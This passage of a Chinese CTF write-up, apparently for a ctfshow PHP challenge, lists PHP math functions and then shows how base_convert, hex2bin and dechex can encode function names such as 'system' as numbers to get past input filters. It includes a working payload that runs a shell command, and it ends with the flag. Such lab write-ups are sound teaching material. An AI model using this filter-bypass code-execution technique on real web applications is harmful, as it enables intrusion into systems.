| [is_nan()](https://www.w3school.com.cn/php/func_math_is_nan.asp) | 判断是否为合法数值。 | 4 |
| [lcg_value()](https://www.w3school.com.cn/php/func_math_lcg_value.asp) | 返回范围为 (0, 1) 的一个伪随机数。 | 4 |
| [log()](https://www.w3school.com.cn/php/func_math_log.asp) | 自然对数。 | 3 |
| [log10()](https://www.w3school.com.cn/php/func_math_log10.asp) | 以 10 为底的对数。 | 3 |
| [log1p()](https://www.w3school.com.cn/php/func_math_log1p.asp) | 返回 log(1 + number)。 | 4 |
| [max()](https://www.w3school.com.cn/php/func_math_max.asp) | 返回最大值。 | 3 |
| [min()](https://www.w3school.com.cn/php/func_math_min.asp) | 返回最小值。 | 3 |
| [mt_getrandmax()](https://www.w3school.com.cn/php/func_math_mt_getrandmax.asp) | 显示随机数的最大可能值。 | 3 |
| [mt_rand()](https://www.w3school.com.cn/php/func_math_mt_rand.asp) | 使用 Mersenne Twister 算法返回随机整数。 | 3 |
| [mt_srand()](https://www.w3school.com.cn/php/func_math_mt_srand.asp) | 播种 Mersenne Twister 随机数生成器。 | 3 |
| [octdec()](https://www.w3school.com.cn/php/func_math_octdec.asp) | 把八进制转换为十进制。 | 3 |
| [pi()](https://www.w3school.com.cn/php/func_math_pi.asp) | 返回圆周率的值。 | 3 |
| [pow()](https://www.w3school.com.cn/php/func_math_pow.asp) | 返回 x 的 y 次方。 | 3 |
| [rad2deg()](https://www.w3school.com.cn/php/func_math_rad2deg.asp) | 把弧度数转换为角度数。 | 3 |
| [rand()](https://www.w3school.com.cn/php/func_math_rand.asp) | 返回随机整数。 | 3 |
| [round()](https://www.w3school.com.cn/php/func_math_round.asp) | 对浮点数进行四舍五入。 | 3 |
| [sin()](https://www.w3school.com.cn/php/func_math_sin.asp) | 正弦。 | 3 |
| [sinh()](https://www.w3school.com.cn/php/func_math_sinh.asp) | 双曲正弦。 | 4 |
| [sqrt()](https://www.w3school.com.cn/php/func_math_sqrt.asp) | 平方根。 | 3 |
| [srand()](https://www.w3school.com.cn/php/func_math_srand.asp) | 播下随机数发生器种子。 | 3 |
| [tan()](https://www.w3school.com.cn/php/func_math_tan.asp) | 正切。 | 3 |
| [tanh()](https://www.w3school.com.cn/php/func_math_tanh.asp) | 双曲正切。 | 4 |

`base_convert`函数可以实现任意进制转换，我们熟知的2进制、10进制、16进制，到了16进制就用到字母`abcde`了，那如果10+26=36进制呢？

是不是可以实现字母全覆盖呢？

实验证明是可行的

![image-20240723013421158](https://oss.n0o0b.com/img/202407230134299.png)

```payload
?c=$abs=base_convert(1751504350,10,36);$acos=base_convert(784,10,36);$abs($acos);
```

![image-20240723021646536](https://oss.n0o0b.com/img/202407230216668.png)

遗憾的是这题有长度和符号限制

那只能另辟蹊径，构造一个GET传参呢？

这样就可以突破字数限制了

可`base_convert`转换的36进制为小写字母，`_GET`为符号加大写字母，不过我们可以构造`hex2bin`函数将`GET`的十六进制编码解码为字符串，而十六进制非纯数字，再把十六进制编码转为十进制

![image-20240723023313747](https://oss.n0o0b.com/img/202407230233850.png)

超了，只能再换个短一点的函数[dechex()](https://www.w3school.com.cn/php/func_math_dechex.asp)(十进制转十六进制)

![image-20240723023318411](https://oss.n0o0b.com/img/202407230233536.png)

拿下

![image-20240723023757208](https://oss.n0o0b.com/img/202407230237362.png)

ctfshow{28941ce0-a42c-45fa-bf39-d45fb4c59989}
